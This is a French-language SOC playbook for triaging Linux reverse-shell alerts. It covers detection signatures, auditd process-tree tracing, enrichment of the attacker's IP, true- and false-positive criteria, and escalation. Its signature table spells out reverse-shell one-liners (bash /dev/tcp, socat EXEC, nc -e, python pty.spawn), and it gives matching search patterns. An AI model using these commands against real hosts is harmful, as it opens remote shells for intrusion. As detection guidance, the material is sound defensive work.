# Playbook 21 — Reverse shell (Linux)

L'alerte signale un **reverse shell** : une connexion **initiée par le serveur vers l'attaquant**, qui offre à ce dernier un terminal interactif. Les SOC traitent ces alertes comme **critiques** : la machine est **déjà compromise** et **un humain** interagit avec elle en ce moment.

| Élément | Valeur |
|:--|:--|
| **Exemples d'alertes** | « Reverse shell detected », « Bash /dev/tcp connection », « Socat EXEC », « Shell spawned by web server » |
| **Sources** | auditd, syslog / cron, Sysmon for Linux, EDR, pare-feu (connexion sortante) |
| **MITRE ATT&CK** | T1059.004 (shell Unix), T1071 (protocole applicatif), T1190 (exploitation d'application exposée) |
| **Gravité par défaut** | **Critical** |

---

## Étape 1 — Reconnaître le reverse shell

| Type | Signature dans la ligne de commande |
|:--|:--|
| **Bash** | `bash -i >& /dev/tcp/<IP>/<port> 0>&1` |
| **Socat** | `socat TCP:<IP>:<port> EXEC:'bash',pty,stderr,setsid` |
| **Python** | `python3 -c '…socket…connect((…));pty.spawn("bash")'` |
| **Netcat** | `nc -e /bin/bash <IP> <port>`, `rm /tmp/f; mkfifo /tmp/f …` |
| **Perl / PHP** | `perl -e 'use Socket;…'`, `php -r '$sock=fsockopen(…)'` |

```bash
ausearch -i -x socat
ausearch -i | grep -E "/dev/tcp|pty.spawn|nc -e|mkfifo"
```

```spl
index=* (CommandLine="*/dev/tcp/*" OR CommandLine="*socat*EXEC*" OR CommandLine="*pty.spawn*" OR CommandLine="*nc -e*")
| table _time, host, user, process, CommandLine
```

De la commande, on extrait immédiatement l'**IP** et le **port** de l'attaquant.

---

## Étape 2 — Remonter l'arbre : d'où vient le shell ?

```bash
ausearch -i -x socat            # ppid=27806 pid=27808
ausearch -i --pid 27806         # parent : /bin/sh -c … (injection de commande ?)
ausearch -i --pid <ppid_suivant> # origine : python3 /opt/app/main.py (application web)
```

| Origine | Interprétation | Playbook |
|:--|:--|:--|
| Application web, `www-data`, `nginx`, `python3 app.py` | **Injection de commandes** ou **web shell** | [24](24-Playbook_Attaque_web.md), [25](25-Playbook_Web_shell.md) |
| **Cron** qui lance un script de `/tmp` toutes les X minutes | Reverse shell **persistant** | [23](23-Playbook_Persistance_Linux.md) |
| Session SSH d'un utilisateur | Compte compromis | [7](07-Playbook_Force_brute_SSH.md) |
| Paquet installé (`pip`, `npm`) | Paquet malveillant (**typosquatting**) | |

---

## Étape 3 — Qu'a fait l'attaquant dans le shell ?

```bash
ausearch -i --ppid <pid_du_shell> | grep proctitle
```

| Commande | Objectif |
|:--|:--|
| `id`, `whoami`, `uname -a`, `ls -la` | Reconnaissance |
| `cat /etc/passwd`, `find / -perm -4000`, `sudo -l` | Préparation de l'**élévation** (playbook [22](22-Playbook_Elevation_privileges_Linux.md)) |
| `wget`, `curl` vers `/tmp` | Téléchargement d'outils (`linpeas.sh`, exploit) |
| `crontab -e`, `useradd`, `authorized_keys` | **Persistance** |

---

## Étape 4 — Enrichir et vérifier la connexion

| Contrôle | Méthode |
|:--|:--|
| IP de l'attaquant | AbuseIPDB, VirusTotal, ASN |
| Connexion **encore active** ? | `ss -tnp`, pare-feu, NetFlow |
| Port | Inhabituel : 4444, 1337, 2525, 9999 |

---

## Vrai ou faux positif ?

| True Positive si… | False Positive si… |
|:--|:--|
| Shell lancé par un **service web** ou un cron de `/tmp` | Outil d'administration à distance documenté (rare) |
| Connexion sortante vers une IP externe inconnue | Exercice de pentest **autorisé**, IP de l'équipe identifiée |
| Commandes de reconnaissance dans le shell | Script interne qui utilise `/dev/tcp` pour un test de port (vérifier la destination) |

---

## Les IOC à relever

IP et port de l'attaquant, commande exacte, utilisateur (`www-data`, `root`…), arbre des processus jusqu'à l'origine, commandes exécutées, fichiers déposés.

---

## Escalader

**Escalade immédiate, priorité critique** : l'attaquant est **actif**. Recommander de couper la connexion sortante et d'isoler le serveur ; transmettre l'arbre des processus et l'application d'origine.

---

## Vu dans le cours

| Cours | Ce qu'on y a vu |
|:--|:--|
| [10.6 — Reverse shells](../01-Cours/10-Linux_Security_Monitoring/10.6-Linux_Threat_Detection_3.md) | `socat` lancé par l'application **TryPingMe** via une injection de commande |
| [13.3 — Alerte Linux](../01-Cours/13-SIEM_Triage_for_SOC/13.3-Linux_Logs.md) | Script `/tmp/…sh` lancé par cron toutes les 5 min, `perl` vers `10.10.101.12:9999` |

---

> [!TIP]
> **À retenir**
> - Signatures : **`/dev/tcp/`**, **`socat … EXEC`**, **`pty.spawn`**, **`nc -e`**.
> - Remonter l'arbre (`ausearch --pid`) jusqu'à l'**origine** : souvent une **application web**.
> - Lister les enfants (`ausearch --ppid`) pour voir **ce que l'attaquant a fait**.
